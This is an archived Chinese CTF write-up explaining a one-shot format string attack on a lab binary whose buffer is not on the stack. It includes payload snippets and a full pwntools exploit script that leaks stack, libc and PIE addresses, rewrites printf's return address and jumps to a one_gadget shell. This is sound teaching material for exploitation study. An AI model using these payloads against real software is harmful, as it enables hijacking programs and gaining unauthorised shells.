---
title: 非栈上的fmt
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/05/27/%E9%9D%9E%E6%A0%88%E4%B8%8A%E7%9A%84fmt
published_at: '2025-05-26'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags: []
summary: 一次有趣的非栈上格式化字符串攻击参考:孤鸿师傅的博客 题目链接:NSS靶场 前言:litctf中出现的一道奇怪的题目,打完比赛后gets师傅告诉我这种题出现过几次,还甩给我一篇博客.结果打开一看,发现是楠哥的文章. 世界可真小
  glibc的知识怎么永远学不完啊 题目分析 题目给了我们栈地址和libc地址,,并给了我们一...
license: 版权归原作者所有
content_hash: sha256:8ac21956e0ce02ccf3e31e5b9ab0d84cae2311909a15ed9c29876134190c6b6f
---

> **原文标题**：非栈上的fmt
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/05/27/%E9%9D%9E%E6%A0%88%E4%B8%8A%E7%9A%84fmt>
> **发布日期**：2025-05-26 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 一次有趣的非栈上格式化字符串攻击

参考:[孤鸿师傅的博客](https://zikh26.github.io/posts/a523e26a.html#%E4%B8%80%E6%AC%A1%E6%A0%BC%E5%BC%8F%E5%8C%96%E5%AD%97%E7%AC%A6%E4%B8%B2%E5%8E%BB%E7%BC%96%E8%BE%91%E4%B8%80%E4%B8%AA%E4%B8%8D%E5%AD%98%E5%9C%A8%E7%9A%84%E6%8C%87%E9%92%88)

题目链接:[NSS靶场](https://www.nssctf.cn/problem/6791)

## 前言:

litctf中出现的一道奇怪的题目,打完比赛后gets师傅告诉我这种题出现过几次,还甩给我一篇博客.结果打开一看,发现是楠哥的文章.

世界可真小

glibc的知识怎么永远学不完啊

## 题目分析

![1748334264961](./images/01.webp)

题目给了我们栈地址和libc地址,,并给了我们一次非栈上格式化字符串的机会,之后立马使用_exit(0)退出

由于使用的是_exit(0)我们无法使用exit_hook或FSOP

本题几乎是摆明了要让我们修改printf的返回地址

### 回顾:非栈上格式化字符串实现任意地址写

在常规的非栈上格式化字符串利用中,我们总是有着无限的格式化机会

我们会

- 修改栈上的三联栈链,使得链尾的地址在栈上拥有一个可以指向任意栈地址的二联栈链
- 然后对二联栈链进行格式化攻击,使得返回地址/got表被修改

可以看到常规的一次非栈上格式化字符串攻击至少需要两次printf调用,很明显此时我们没有这个条件

### 新手法:利用包含$符和非$符的解析速度差异一次性修改三联栈链和二联栈链

我们知道,$xxxp会被直接解析为第xxx个参数的地址,比如我们想表示第九个参数的地址,可以使用%9$p

但我们还有另一种手法,还记得刚刚学格式化字符串时的%p%p%p%p%p%p…

每一个%符都会将解析符号对应的参数自动向后移动

如果我们使用了8个%p,然后使用%n,此时前8个%p被打印出的字符串长度就会被写入第九个参数指向的地址

### 第一枚攻击载荷

那我们就可以使用这个手法,实现在栈上写入一个包含printf返回地址的三联栈链,同时对返回地址进行修改,使得执行流回到read

```python
key=ret&0xffff#ret为printf返回地址
payload =b"%p"*9
payload+=f"%{key-92}c%hn".encode()#92为9个%p打印出的字符串的长度
payload+=f"%{0x100BA-key}c".encode()+b"%39$hhn"
#gdb.attach(io,"b *$rebase(0x8DC)")
io.send(payload.ljust(0x100,b'\x00'))#1
```

可以看到,我们成功将返回地址修改为read,此时我们可以进行二次读入

![1748335453145](./images/02.webp)

同时还拥有了三联和二联栈链

![1748335538861](./images/03.webp)

在后续的攻击中,我们可以直接对%39$hn进行修改,就不需要再使用大量%p与%n竞争了

同时我们还通过大量%p获得了PIE,现在可以使用elf中的gadget了

### 后续利用

此时我们拥有了无限次格式化字符串的机会,那问题就转化为了普通的非栈上格式化字符串问题

- 不过有一点需要注意的就是我们已经占用了一条栈链用于修改返回地址,我们想要继续利用还需要另一条三联栈链.刚刚好,栈中一般都会有包含elf文件名和/bin/bash的栈链
- 同时我们不能直接对printf的返回地址进行修改,而是对printf返回地址的下一条地址进行修改,修改好后一次性把printf返回地址修改为elf中一个ret的地址,这样就不会影响无限次的格式化机会
- 本题中刚刚好有一个one_gadget可以在printf返回时被使用,这就节约了我们几步

## EXP

```python
from pwn import *
io=process('./pwn')
#io=remote("node1.anna.nssctf.cn",28653)
libc=ELF('./libc-2.31.so')
def bug():
    gdb.attach(io)
io.recvuntil(b"ift 1 is ")
stack=int(io.recv(14),16)
io.recvuntil(b"ift 2 is ")
base=int(io.recv(14),16)-libc.sym.puts
print(f"stack=>{hex(stack)}\nbase=>{hex(base)}")
ret=stack-15
print(f"ret->{hex(ret)}")
key=ret&0xffff
print(hex(key))

one=base+0xe3b01
t1=one&0xffff
t2=(one>>16)&0xffff
t3=(one>>32)&0xffff
print(hex(one))
print(hex(t1))
print(hex(t2))
print(hex(t3))
payload =b"%p"*9
payload+=f"%{key-92}c%hn".encode()
payload+=f"%{0x100BA-key}c".encode()+b"%39$hhn"
gdb.attach(io,"b *$rebase(0x8DC)")
io.send(payload.ljust(0x100,b'\x00'))#1
io.recvuntil(b'0x')
pie=int(io.recv(12),16)-0x201060
payload =f"%{key+8}c%27$hn".encode()
payload+=f"%{0x1000BA-key-8}c".encode()+b"%39$hhn"
io.send(payload.ljust(0x100,b'\x00'))#2

payload=f"%{t1}c%41$hn%{0x1000BA-t1}c%39$hhn".encode()
io.send(payload.ljust(0x100,b'\x00'))#3
#================================================================
payload =f"%{key+8+2}c%27$hn".encode()
payload+=f"%{0x1000BA-key-8-2}c".encode()+b"%39$hhn\x00"

io.send(payload.ljust(0x100,b'\x00'))#4
payload=f"%{t2}c%41$hn%{0x1000BA-t2}c%39$hhn\x00".encode()
io.send(payload.ljust(0x100,b'\x00'))#5
#===============================================================
payload =f"%{key+8+4}c%27$hn".encode()
payload+=f"%{0x1000BA-key-8-4}c".encode()+b"%39$hhn\x00"
io.send(payload.ljust(0x100,b'\x00'))#6

payload=f"%{t3}c%41$n%{0x1000BA-t3}c%39$hhn\x00".encode()
io.send(payload.ljust(0x100,b'\x00'))#7
#===============================================================
ret=(pie+0x954)&0xffff
payload=f"%{ret}c".encode()+b"%39$hn\x00"
io.send(payload.ljust(0x100,b'\x00'))#8
io.interactive()
```
